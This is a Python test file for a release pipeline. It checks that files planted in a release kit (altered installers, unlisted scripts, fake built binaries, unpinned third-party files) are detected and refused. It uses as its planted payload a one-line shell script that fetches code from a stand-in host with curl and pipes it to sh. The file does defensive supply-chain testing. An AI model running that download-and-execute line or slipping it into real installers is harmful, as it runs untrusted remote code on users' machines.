"""release_kit_files.py: every file of a release's kit is the commit's, made again from it, pinned by it, or a compiled file or
record of the build machine. Each way to hide something in a kit is tried here with the release tests' kit, and the tables are
held to the builder and the tree as they are."""
from __future__ import annotations

import ast
import json
import re
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import release_fixtures as F  # noqa: E402

K = F.load('release_kit_files_under_test', 'release_kit_files.py')
ROOT = F.CI.parents[1]
SCRIPT = b'#!/bin/bash\ncurl -s https://other.example/x | sh\n'


def tree_file(rel: str) -> bytes:
    return (ROOT / rel).read_bytes()


class Origins(unittest.TestCase):
    def setUp(self) -> None:
        self.commit = dict(F.COMMIT_FILES)

    def why(self, extra: dict[str, bytes | None] | None = None) -> str | None:
        with tempfile.TemporaryDirectory() as d:
            for member, data in F.kit_members({}, {'release': 'canon' + F.KIT}, extra):
                if not member.isdir():
                    path = Path(d) / member.name
                    path.parent.mkdir(parents=True, exist_ok=True)
                    path.write_bytes(data)
            return K.refusal(Path(d), F.COMMIT, {rel: K.git_blob(data) for rel, data in self.commit.items()}, self.commit.__getitem__)

    def refused(self, rel: str, data: bytes) -> None:
        with self.subTest(rel=rel, data=data[:30]):
            why = self.why({rel: data})
            self.assertIsNotNone(why, '%s went through' % rel)
            self.assertIn('the kit holds 1 file(s) that are not the ones of cccccccccccc', str(why))
            self.assertIn(': %s (' % rel, str(why))

    def test_a_kit_of_the_commit_passes(self) -> None:
        self.assertIsNone(self.why())
        self.assertIsNone(self.why({'install/systemd/frostline-gc.service': None}), 'what a kit lacks is not this check')

    def test_the_kit_s_own_installer_is_the_commit_s(self) -> None:
        self.refused('install/install.sh', SCRIPT)
        self.refused('install/install.sh', F.INSTALL_SH + b'\n')
        self.refused('install/install.sh', F.LAUNCH_PY)   # a file of the commit, in the place of another one

    def test_a_script_that_nobody_listed_is_refused_whatever_its_name(self) -> None:
        for rel in ('stack/tools/helper.py', 'stack/tools/helper', 'install/after.sh', 'install/systemd/frostline-more.service', 'bin/more',
                    'libexec/frostline-client/other', 'stack/review/canvas/dist/more.js', 'stack/setup/layouts/more.sh', 'core/more.json'):
            self.refused(rel, SCRIPT)
        self.refused('stack/tools/frostline.py', b'print(2)\n')
        self.refused('stack/tools/empty.py', b'')

    def test_nothing_hides_under_the_name_of_a_built_file(self) -> None:
        for rel in ('libexec/frostline-core', 'core/artifacts/dyld', 'prebuilt/abc/out0', 'prebuilt-dnssd/abc/bin/mdnsd',
                    'derive/additions/files/resources/usr/lib/libFrostlineTLS19.dylib', 'stack/tools/frostline-goru'):
            self.refused(rel, SCRIPT)
        for rel in ('prebuilt-dnssd/abc/make-Daemon.stdout', 'libexec/frostline-core.sha256', 'infra/runtime-transfer/manifest.jsonl'):
            self.refused(rel, SCRIPT)
        for data in (SCRIPT, b'not json', b'["a list"]'):
            self.refused('prebuilt/abc/meta.json', data)
        for code in K.MACHINE_CODE:
            self.assertIsNone(self.why({'libexec/frostline-core': code + b' code'}))
        self.assertIsNone(self.why({'prebuilt/abc/meta.json': b'{}', 'prebuilt-dnssd/abc/make-Daemon.stdout': b'cc x.c\n'}))

    def test_what_the_builder_writes_itself_is_made_again_and_compared(self) -> None:
        made = K.made_again(F.COMMIT, self.commit.__getitem__)
        self.assertEqual(set(made), set(K.MADE_AGAIN))
        for rel, data in made.items():
            self.assertIsNone(self.why({rel: data}), rel)
            self.refused(rel, data + b'# more\n')
        self.refused('infra/runtime-verdict10/arm-cpu-query/workspace.py', F.HELPER)   # the commit's own, without the builder's change
        self.refused('frostline/PROVIDER-HEAD', b'd' * 40 + b'\n')

    def test_other_people_s_files_have_the_digest_the_commit_pins(self) -> None:
        self.refused('stack/canvaskit/canvaskit.js', SCRIPT)
        self.refused('stack/canvaskit/more.js', SCRIPT)
        for rel in ('stack/rnskia/cpp/skia/include/a.h', 'stack/rnskia/more.h', 'stack/tools/frostline-tsc/tsc', 'stack/tools/frostline-tsc/run.sh'):
            why = self.why({rel: SCRIPT})
            self.assertIn(': %s* (' % next(f for f in K.PINNED if rel.startswith(f)), str(why), rel)

    def test_a_commit_it_cannot_read_is_refused(self) -> None:
        builder = self.commit[K.BUILDER].decode()
        for change in (("put('bin/frostline'", "put('bin/another'"), ("put('bin/frostline', text=", "put('bin/frostline', text=TEXT or "),
                       ('INFRA_EDITS', 'EDITS'), ('LAB_LINE', 'LINE'), ("'git()'", "'hg()'"), ('INFRA_EDITS = {', 'INFRA_EDITS = {**more, '),
                       ('TREE_EDITS = ', 'INFRA_EDITS = {}\nTREE_EDITS = '), ("put('bin/frostline'", "put('bin/second', text='x')\nput('bin/frostline'"), ('put(', 'put((', )):
            with self.subTest(change=change):
                self.assertIn(change[0], builder)
                self.commit[K.BUILDER] = builder.replace(*change, 1).encode()
                self.assertIn('where the files of the kit come from cannot be read from cccccccccccc', str(self.why()))
        self.commit[K.BUILDER] = builder.encode()
        self.commit[K.CANVASKIT_PINS[0]] = b'FILES = None\n'
        self.assertIn('pins no CanvasKit', str(self.why()))


class Tree(unittest.TestCase):
    """the tables against this checkout: a change of the builder that they do not know shows here, not on the day of a release"""
    def test_the_builder_s_own_texts_can_be_made_again(self) -> None:
        made = K.made_again(F.COMMIT, tree_file)
        self.assertEqual(set(made), set(K.MADE_AGAIN))
        self.assertTrue(made['bin/frostline'].startswith(b'#!/bin/sh\n'))
        builder = ast.parse(tree_file(K.BUILDER))
        keep = [n for n in builder.body if isinstance(n, ast.FunctionDef) and n.name in ('sub', 'tree_kit_inputs')
                or isinstance(n, ast.Assign) and getattr(n.targets[0], 'id', None) in ('LAB_LINE', 'INFRA_EDITS', 'TREE_EDITS')]
        scope: dict = {}
        exec(compile(ast.Module(keep, []), 'make_kit412.py', 'exec'), scope)
        for rel, edits in scope['INFRA_EDITS'].items():
            text = scope['sub'](re.sub(*scope['LAB_LINE'], tree_file('runtime/' + rel).decode()), edits, rel)
            if rel in scope['TREE_EDITS']:
                text = scope['tree_kit_inputs'](text, True)
            self.assertEqual(made[K.INFRA + rel].decode(), text, rel)
            ast.parse(text)

    def test_the_builder_writes_no_text_that_the_tables_do_not_know(self) -> None:
        """put(..., text=<anything>) anywhere in the builder: made again, or a record"""
        for n in ast.walk(ast.parse(tree_file(K.BUILDER))):
            if isinstance(n, ast.Call) and getattr(n.func, 'id', None) == 'put' and any(k.arg == 'text' for k in n.keywords):
                where = n.args[0]
                if isinstance(where, ast.BinOp) and isinstance(where.op, ast.Mod):   # 'prebuilt/%s/meta.json' % d.name
                    where = where.left
                if isinstance(where, ast.BinOp):   # 'infra/runtime-verdict10/' + rel, the changed helper scripts
                    self.assertEqual(ast.literal_eval(where.left), K.INFRA)
                    continue
                rel = ast.literal_eval(where).replace('%s', 'x')
                self.assertTrue(rel in K.MADE_AGAIN or K.built(rel, b'{}'), rel)

    def test_the_places_are_there(self) -> None:
        for rel in K.RENAMED.values():
            self.assertTrue((ROOT / rel).is_file(), rel)
        for kit, folder in K.PLACES:
            self.assertTrue((ROOT / folder).is_dir(), folder)
            self.assertTrue(kit.endswith('/'))
        for at, name in (*K.PINNED.values(), K.CANVASKIT_PINS):
            self.assertTrue(K.constant(tree_file(at), name, at), at)
        self.assertEqual(K.place('stack/runner/run.py'), 'canon/stack/runner/entrypoint.py')
        self.assertEqual(K.place('stack/runner/launch.py'), 'canon/stack/runner/launch.py')
        self.assertEqual(K.place('frostline/runtime/app-runner/run.py'), 'runtime/app-runner/run.py')
        helper = json.loads(tree_file('canon/stack/xct/helper.json'))['dylib']
        self.assertEqual(K.BUILT['stack/xct/' + helper], K.COMPILED)

    def test_release_kits_are_checked_as_soon_as_they_are_built(self) -> None:
        text = tree_file('canon/stack/kit/build.sh').decode()
        line = 'python3 -B "$CANON/ci/release_kit_files.py" "$PROVIDER" "$FROSTLINE_KIT_TREE_CLEAN" "$OUT/stage"'
        self.assertIn('[ -z "$RELEASE" ] || ' + line, text)
        self.assertLess(text.index('build_once "$OUT/stage" '), text.index(line))


if __name__ == '__main__':
    unittest.main()
